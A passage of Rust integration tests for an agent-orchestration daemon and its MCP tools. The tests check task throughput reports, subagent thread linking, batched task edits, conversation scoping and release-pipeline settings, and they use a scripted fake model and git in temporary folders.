    let mut expected: Vec<Row> = (0..25).map(|n| row(hour(n), [0; 5])).collect();
    expected[0] = row(hour(0), [4, 0, 1, 0, 3]);
    expected[1] = row(hour(1), [0, 3, 0, 0, 0]);
    expected[24] = row(hour(24), [1, 0, 0, 1, 0]);
    assert_eq!(by_hour.rows, expected, "{titles:?}");
    let totals = Totals {
        opened: 5,
        done: 3,
        cancelled: 1,
        reflections_closed: 1,
        open_at_start: 0,
        open_at_end: 0,
    };
    assert_eq!(by_hour.totals, totals);

    let by_day = client
        .request(x100_proto::TaskThroughput {
            project: id,
            range: Range::default(),
            filter: Default::default(),
        })
        .await
        .unwrap();
    let day = |n: u64| Timestamp::from_millis(START - START % 86_400_000 + n * 86_400_000);
    assert_eq!(
        by_day.rows,
        [row(day(0), [4, 3, 1, 0, 0]), row(day(1), [1, 0, 0, 1, 0])]
    );
    assert_eq!(by_day.totals, totals);

    let table = call(&mcp, "task_throughput", json!({ "project": project })).await;
    let (d0, d1) = (label(Bucket::Day, day(0)), label(Bucket::Day, day(1)));
    assert!(
        table.ends_with(&format!(
            "| {d0} | 4 | 3 | 1 | 0 | 0 |\n| {d1} | 1 | 0 | 0 | 1 | 0 |\n| total | 5 | 3 | 1 | 1 | 0 |"
        )),
        "{table}"
    );
    let hours = call(
        &mcp,
        "task_throughput",
        json!({
            "bucket": "hour",
            "from": label(Bucket::Hour, hour(0)),
            "to": label(Bucket::Hour, hour(1)),
        }),
    )
    .await;
    let (h0, h1) = (label(Bucket::Hour, hour(0)), label(Bucket::Hour, hour(1)));
    assert!(
        hours.ends_with(&format!(
            "| {h0} | 4 | 0 | 1 | 0 | 3 |\n| {h1} | 0 | 3 | 0 | 0 | 0 |\n| total | 4 | 3 | 1 | 0 | 0 |"
        )),
        "{hours}"
    );
    let spare = call(
        &mcp,
        "task_throughput",
        json!({ "project": project, "query": "Spare page" }),
    )
    .await;
    assert!(
        spare.ends_with(&format!(
            "| {d0} | 1 | 0 | 1 | 0 | 0 |\n| {d1} | 0 | 0 | 0 | 0 | 0 |\n| total | 1 | 0 | 1 | 0 | 0 |"
        )),
        "{spare}"
    );
    let (refused, is_error) = try_call(
        &mcp,
        "task_throughput",
        json!({ "from": label(Bucket::Day, day(2)), "to": label(Bucket::Day, day(0)) }),
    )
    .await;
    assert!(
        is_error && refused.contains("before it starts"),
        "{refused}"
    );

    let cli = |args: &[&str]| {
        let out = Command::new(binary_of("x100", "x100-tui"))
            .arg("--socket")
            .arg(daemon.socket())
            .args(["tasks", "throughput", "--project", &project])
            .args(args)
            .env("X100_NO_KEYCHAIN", "1")
            .output()
            .expect("x100 runs");
        assert!(out.status.success(), "{out:?}");
        String::from_utf8(out.stdout).unwrap()
    };
    assert_eq!(
        cli(&[]),
        format!("{d0}\t4\t3\t1\t0\t0\n{d1}\t1\t0\t0\t1\t0\ntotal\t5\t3\t1\t1\t0\t0\n")
    );
    let json: x100_core::task_history::throughput::Throughput = serde_json::from_str(&cli(&[
        "--json",
        "--bucket",
        "hour",
        "--from",
        &h0,
        "--to",
        &label(Bucket::Hour, hour(24)),
    ]))
    .unwrap();
    assert_eq!(json, by_hour);
    assert_eq!(
        cli(&["--status", "cancelled"]),
        format!("{d0}\t1\t0\t1\t0\t0\n{d1}\t0\t0\t0\t0\t0\ntotal\t1\t0\t1\t0\t0\t0\n")
    );

    mcp.cancel().await.expect("the session ends");
    let _ = server.wait().await;
    drop(daemon);
}

const THREAD_SCRIPT: &str = r##"
[harness]
name = "fake-threads"

[[model]]
model = "fake-one"
context_window = 200000
cache_lifetime_secs = 604800
efforts = ["low", "medium", "high", "max"]
price = { input = 1.0, output = 5.0 }

[[turn]]
when = { start_pack_contains = "NAME: Lead\n", input_contains = "\nShow a thread" }
steps = [
  { call = { task = { raise = { title = "Show a thread", ask = "Show a thread.", attachments = [], specs = ["specs/request.md#request"] } } }, save = "requested" },
  { text = "Ready to inspect the task." },
  { call = { wait = { task = "{{requested.task}}", progress = { note = "Waiting for the inspection request.", done = 5 } } } },
]

[[turn]]
when = { start_pack_contains = "NAME: Lead\n", input_contains = "\nInspect the task" }
steps = [
  { thinking = "Is a helper worth it here?", source = "t-1" },
  { run = "true" },
  { text = "Asking a helper to look.", source = "t-2" },
  { child = "run-1", start = "Explore", detail = "look around" },
  { child = "run-1", say = "The log is read in x100-store.", source = "c-1" },
  { call = { load_skill = { name = "design" } } },
  { text = "That is the turn." },
]
after_end = [
  { child = "run-1", say = "And served by x100d.", source = "c-2" },
  { child = "run-1", end = "Found where the log is read." },
]

[[turn]]
repeat = true
steps = [{ text = "noted" }]
"##;

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_run_is_read_as_a_thread_with_its_subagent_linked_and_the_task_lists_its_threads() {
    let Session {
        daemon: _daemon,
        mut server,
        mcp,
    } = session(THREAD_SCRIPT).await;
    let folder = tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).unwrap();
    std::fs::create_dir(folder.path().join("specs")).unwrap();
    std::fs::write(
        folder.path().join("specs/request.md"),
        "# Request\n\n## Request\nWhat the builder asked for.\n",
    )
    .unwrap();
    let dir = folder.path().canonicalize().unwrap().display().to_string();
    let created = call(&mcp, "new_project", json!({ "kind":"local", "path": dir })).await;
    let project = id_in(&created, "Created project", "prj_");
    let sent = call(&mcp, "send", json!({ "message": "Show a thread" })).await;

    wait_for_since(&mcp, "inbox", "Ready to inspect the task.", after(&sent)).await;
    call(&mcp, "send", json!({ "message": "Inspect the task" })).await;

    let started = Instant::now();
    let link = loop {
        let listed = call(
            &mcp,
            "thread",
            json!({"project": project, "kind":"subagent"}),
        )
        .await;
        let parsed: serde_json::Value = serde_json::from_str(&listed).unwrap();
        if let Some(hit) = parsed["passages"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["outcome"].is_string())
        {
            break hit.clone();
        }
        assert!(started.elapsed() < WAIT, "no child ended: {listed}");
        tokio::time::sleep(Duration::from_millis(100)).await;
    };
    let child = link["child"].as_str().unwrap().to_owned();
    let project_lead = link["reference"]["thread"].as_str().unwrap().to_owned();
    assert_eq!(link["quote"], "look around");
    assert_eq!(child, format!("{project_lead}/run-1"));
    let own = call(&mcp, "thread", json!({"project":project,"thread":child})).await;
    assert!(own.contains("The log is read in x100-store."), "{own}");
    assert!(own.contains("And served by x100d."), "{own}");
    assert!(!own.contains("Is a helper worth it here?"), "{own}");
    let mut after = 0;
    let mut positions = std::collections::BTreeSet::new();
    let mut text = String::new();
    loop {
        let page = call(
            &mcp,
            "thread",
            json!({"project":project,"thread":project_lead,"after":after,"limit":3}),
        )
        .await;
        let parsed: serde_json::Value = serde_json::from_str(&page).unwrap();
        let rows = parsed["passages"].as_array().unwrap();
        if rows.is_empty() {
            break;
        }
        for row in rows {
            after = row["reference"]["position"].as_u64().unwrap();
            assert!(positions.insert(after));
            text.push_str(row["quote"].as_str().unwrap());
        }
    }
    assert!(
        text.contains("Is a helper worth it here?") && text.contains("Asking a helper to look."),
        "{text}"
    );
    assert!(!text.contains("The log is read in x100-store."), "{text}");
    let tasks = call(&mcp, "tasks", json!({ "project": project })).await;
    let task = id_in(&tasks, "Show a thread", "tsk_");
    let task_text = call(&mcp, "task", json!({ "project": project, "task": task })).await;
    assert!(
        task_text.contains("Threads that acted for this task"),
        "{task_text}"
    );
    assert!(task_text.contains(&child), "{task_text}");
    assert!(task_text.contains(&project_lead), "{task_text}");
    let by_task = call(&mcp, "thread", json!({ "project": project, "task": task })).await;
    assert!(by_task.contains(&project_lead), "{by_task}");
    let missing = call(
        &mcp,
        "thread",
        json!({"project":project,"thread":"unknown"}),
    )
    .await;
    assert_eq!(
        serde_json::from_str::<serde_json::Value>(&missing).unwrap()["passages"],
        json!([])
    );
    let plain = call(&mcp, "usage", json!({ "project": project })).await;
    assert!(plain.starts_with("The project: "), "{plain}");
    assert!(plain.contains("Tokens by agent:\n- Lead agt_"), "{plain}");
    assert!(!plain.contains("shell program"), "{plain}");
    let by_tool = call(
        &mcp,
        "usage",
        json!({ "project": project, "by_tool": true }),
    )
    .await;
    assert!(by_tool.contains("| shell program | calls |"), "{by_tool}");
    assert!(
        by_tool.contains("| true | 1 | 0 | 0 | – | 0 |"),
        "{by_tool}"
    );
    assert!(by_tool.contains("| run | 1 | 0 | 0 | – |"), "{by_tool}");
    assert!(by_tool.contains("| true | 0 | 0 | agt_"), "{by_tool}");
    let lead = call(
        &mcp,
        "usage",
        json!({ "project": project, "agent": "Lead", "by_tool": true }),
    )
    .await;
    assert!(lead.starts_with("Lead: "), "{lead}");
    assert!(lead.contains("| true | 1 |"), "{lead}");
    let (unknown, failed) = try_call(
        &mcp,
        "usage",
        json!({ "project": project, "agent": "Nobody", "by_tool": true }),
    )
    .await;
    assert!(failed && unknown.contains("no agent Nobody"), "{unknown}");
    let _ = server.kill().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn builder_edits_a_paused_project_in_batches() {
    let Session {
        mcp,
        mut server,
        daemon: _daemon,
    } = session(SCRIPT).await;
    let dir = tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).unwrap();
    std::fs::write(dir.path().join("README.md"), "Evidence").unwrap();
    std::fs::create_dir(dir.path().join("specs")).unwrap();
    std::fs::write(
        dir.path().join("specs/work.md"),
        "# Work\n\n## Offline edits\nWork offline.\n",
    )
    .unwrap();
    let created = call(
        &mcp,
        "new_project",
        json!({"kind":"local","path":dir.path()}),
    )
    .await;
    let project = id_in(&created, "Created project", "prj_");
    call(&mcp, "pause", json!({"project":project})).await;
    let batch = json!({"items":[{"title":"Manual edit","request_id":"manual","assignee":"builder"},{"request_id":"bad","title":""},{"title":"Open issue","request_id":"next"}]});
    let create = call(&mcp, "create_task", batch.clone()).await;
    let rows: Value = serde_json::from_str(&create).unwrap();
    assert_eq!(rows[1]["code"], "rejected");
    assert_eq!(rows[2]["number"], 2);
    let task = rows[0]["task"].as_str().unwrap();
    let other = rows[2]["task"].as_str().unwrap();
    let revision = rows[0]["revision"].as_u64().unwrap();
    let retry: Value = serde_json::from_str(&call(&mcp, "create_task", batch).await).unwrap();
    assert_eq!(rows, retry);
    let spec = "specs/work.md#offline-edits";
    let (first, second) = tokio::join!(
        call(
            &mcp,
            "update_task",
            json!({"items":[{"task":task,"title":"Manual release","parent":other}]})
        ),
        call(
            &mcp,
            "update_task",
            json!({"items":[{"task":task,"ask":"Ship it","priority":"urgent","size":4,"specs":[spec]}]})
        )
    );
    for reply in [first, second] {
        let row: Value = serde_json::from_str(&reply).unwrap();
        assert_eq!(row[0]["task"], task, "{row}");
    }
    let stale = call(
        &mcp,
        "update_task",
        json!({"items":[{"task":task,"title":"stale","if_revision":revision}]}),
    )
    .await;
    assert!(stale.contains("current revision"), "{stale}");
    let list = call(&mcp, "tasks", json!({})).await;
    assert!(
        list.lines()
            .any(|l| l.starts_with("  T-") && l.contains("Manual release") && l.contains("S4")),
        "{list}"
    );
    let view = call(&mcp, "task", json!({"task":task})).await;
    assert!(
        view.contains("Ship it")
            && view.contains("Specs: specs/work.md#offline-edits")
            && view.contains("Assignee: builder"),
        "{view}"
    );
    assert!(list.contains("assigned to builder"), "{list}");
    let listed = call(&mcp, "specs", json!({})).await;
    assert!(
        listed.contains("Offline edits `specs/work.md#offline-edits` · linked by T-001")
            && !listed.contains("·  ·"),
        "{listed}"
    );
    let generated = call(
        &mcp,
        "create_task",
        json!({"title":"Fresh","request_id":null}),
    )
    .await;
    assert!(generated.contains("tsk_"), "{generated}");
    let found = call(&mcp, "tasks", json!({"assignee":["builder"]})).await;
    assert!(
        found.contains("Manual release") && !found.contains("Fresh"),
        "{found}"
    );
    let git = |args: &[&str]| {
        let output = std::process::Command::new("git")
            .arg("-C")
            .arg(dir.path())
            .args(args)
            .output()
            .unwrap();
        assert!(
            output.status.success(),
            "git {args:?}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        String::from_utf8(output.stdout).unwrap().trim().to_owned()
    };
    git(&["branch", "-m", "master"]);
    let main = git(&["rev-parse", "refs/heads/master"]);
    git(&["switch", "-c", "unmerged"]);
    git(&[
        "-c",
        "user.name=Builder",
        "-c",
        "user.email=builder@example.invalid",
        "commit",
        "--allow-empty",
        "-m",
        "outside main",
    ]);
    let side = git(&["rev-parse", "HEAD"]);
    git(&["switch", "master"]);
    let results:Value=serde_json::from_str(&call(&mcp,"update_task",json!({"items":[{"task":task,"state":"done","sha":side},{"task":task,"state":"done","sha":main},{"task":other,"state":"discard","reason":"same work","survivor":task}]})).await).unwrap();
    assert_eq!(results[0]["code"], "rejected");
    assert_eq!(results[1]["task"], task);
    assert_eq!(results[2]["task"], other);
    let reopened=call(&mcp,"update_task",json!({"items":[{"task":task,"state":"reopen","priority":"urgent","size":3,"specs":[]},{"task":task,"state":"cancel","reason":"Stopped by builder"}]})).await;
    assert!(!reopened.contains("reason"), "{reopened}");
    mcp.cancel().await.unwrap();
    server.wait().await.unwrap();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn project_conversations_scope_chat_wait_and_question_answers() {
    let Session {
        daemon: _daemon,
        mut server,
        mcp,
    } = session(THREE).await;
    let created = call(
        &mcp,
        "new_project",
        json!({
            "kind":"new", "name":"Conversations", "message":"Ask me three things"
        }),
    )
    .await;
    wait_for_since(&mcp, "chat", "Restart on current main?", after(&created)).await;
    let primary = call(&mcp, "chat", json!({"conversation":"primary"})).await;
    let question = id_in(&primary, "open question", "msg_");
    let sent = call(
        &mcp,
        "send",
        json!({"conversation":"new","message":"Release schedule"}),
    )
    .await;
    let root = id_in(&sent, "Sent", "msg_");
    assert!(
        sent.contains(&format!("conversation={root}")) && !sent.contains("answering"),
        "{sent}"
    );
    let listed = call(&mcp, "conversations", json!({})).await;
    assert!(
        listed.starts_with("primary ") && listed.lines().nth(1).unwrap().starts_with(&root),
        "{listed}"
    );
    let (why, rejected) = try_call(
        &mcp,
        "send",
        json!({
            "conversation":root, "in_reply_to":question, "choice":1
        }),
    )
    .await;
    assert!(rejected && why.contains("different conversation"), "{why}");
    let posted = call(
        &mcp,
        "post",
        json!({
            "to":"lead", "conversation":root, "text":"Check the calendar"
        }),
    )
    .await;
    assert!(posted.contains(&format!("conversation={root}")), "{posted}");
    let follow = call(
        &mcp,
        "send",
        json!({"conversation":root, "message":"Review dates"}),
    )
    .await;
    assert!(!follow.contains("answering"), "{follow}");
    let answer = call(&mcp, "send", json!({"choice":2})).await;
    assert!(
        answer.contains(&format!("answering {question}")),
        "{answer}"
    );
    let extra = call(&mcp, "chat", json!({"conversation":root})).await;
    assert!(
        extra.contains("Release schedule")
            && extra.contains("Check the calendar")
            && extra.contains("Review dates"),
        "{extra}"
    );
    assert!(
        !extra.contains("open question") && !extra.contains("Ask me three things"),
        "{extra}"
    );
    let all = call(&mcp, "chat", json!({})).await;
    assert!(
        all.contains(&format!("[conversation={root}]: Review dates")),
        "{all}"
    );
    let waited = call(
        &mcp,
        "wait",
        json!({
            "conversation":root, "after":after(&sent), "timeout_secs":1
        }),
    )
    .await;
    assert!(
        waited.contains("Review dates") && waited.ends_with(&format!("conversation={root}")),
        "{waited}"
    );
    assert!(!waited.contains(&format!("answers {question}")), "{waited}");
    mcp.cancel().await.unwrap();
    let _ = server.wait().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_release_pipeline_is_set_read_and_refused_over_mcp() {
    let Session {
        daemon,
        server: _server,
        mcp,
    } = bare_session().await;
    let setup = Client::connect(Options::new(daemon.socket(), "any-host"))
        .await
        .expect("the daemon answers");
    any_host::on_any_host(&setup).await;
    let (_folder, project, _) = local_project(&mcp).await;
    let settings = || call(&mcp, "settings", json!({ "project": project }));
    let line = |text: &str| {
        text.lines()
            .find(|l| l.starts_with("Release pipeline:"))
            .unwrap_or_else(|| panic!("no pipeline line in\n{text}"))
            .to_owned()
    };
    assert_eq!(
        line(&settings().await),
        "Release pipeline: none  change {\"pipeline\": []}"
    );
    let change = |value: Value| json!({ "project": project, "change": value });
    call(
        &mcp,
        "change_setting",
        change(json!({ "after_merge": { "command": "make install" } })),
    )
    .await;
    let stages = json!([
        { "name": "ship", "command": "make ship", "environment": "staging", "needs_yes": true },
        { "name": "release", "command": "make release", "environment": "production" }
    ]);
    call(
        &mcp,
        "change_setting",
        change(json!({ "pipeline": stages })),
    )
    .await;
    let shown = line(&settings().await);
    assert!(
        shown.starts_with(
            "Release pipeline: after-merge (development, no yes, make install) -> \
             ship (staging, asks yes, make ship) -> release (production, no yes, make release)"
        ),
        "{shown}"
    );
    for refused in [
        json!([{ "name": "ship", "command": " ", "environment": "staging", "needs_yes": false }]),
        json!([
            { "name": "ship", "command": "a", "environment": "staging", "needs_yes": false },
            { "name": "ship", "command": "b", "environment": "staging", "needs_yes": false }
        ]),
        json!([{ "name": "after-merge", "command": "make", "environment": "development", "needs_yes": false }]),
    ] {
        let (text, is_error) = try_call(
            &mcp,
            "change_setting",
            change(json!({ "pipeline": refused })),
        )
        .await;
        assert!(is_error, "refused: {text}");
    }
    assert_eq!(
        line(&settings().await),
        shown,
        "a refused change leaves the stages as they were"
    );
    call(&mcp, "change_setting", change(json!({ "pipeline": [] }))).await;
    assert!(
        line(&settings().await)
            .starts_with("Release pipeline: after-merge (development, no yes, make install)")
    );
    assert!(!line(&settings().await).contains("ship"));
}
